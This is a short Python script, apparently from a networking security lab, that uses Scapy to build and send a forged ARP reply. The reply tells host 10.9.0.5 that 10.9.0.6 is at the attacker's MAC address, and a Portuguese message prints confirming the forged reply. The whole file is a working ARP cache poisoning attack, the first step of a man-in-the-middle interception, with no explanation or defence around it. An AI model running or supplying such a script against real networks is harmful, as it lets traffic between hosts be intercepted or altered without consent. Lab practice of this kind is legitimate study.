from scapy.all import *

IP_A = "10.9.0.5"
MAC_A = "02:42:0a:09:00:05"
IP_B = "10.9.0.6"
MAC_M = "02:42:0a:09:00:69"

E = Ether(dst=MAC_A, src=MAC_M)
A = ARP()
A.op = 2
A.hwsrc = MAC_M
A.psrc = IP_B
A.hwdst = MAC_A
A.pdst = IP_A

pkt = E / A
sendp(pkt, iface="eth0")
print("ARP reply forjado enviado: %s esta em %s" % (IP_B, MAC_M))
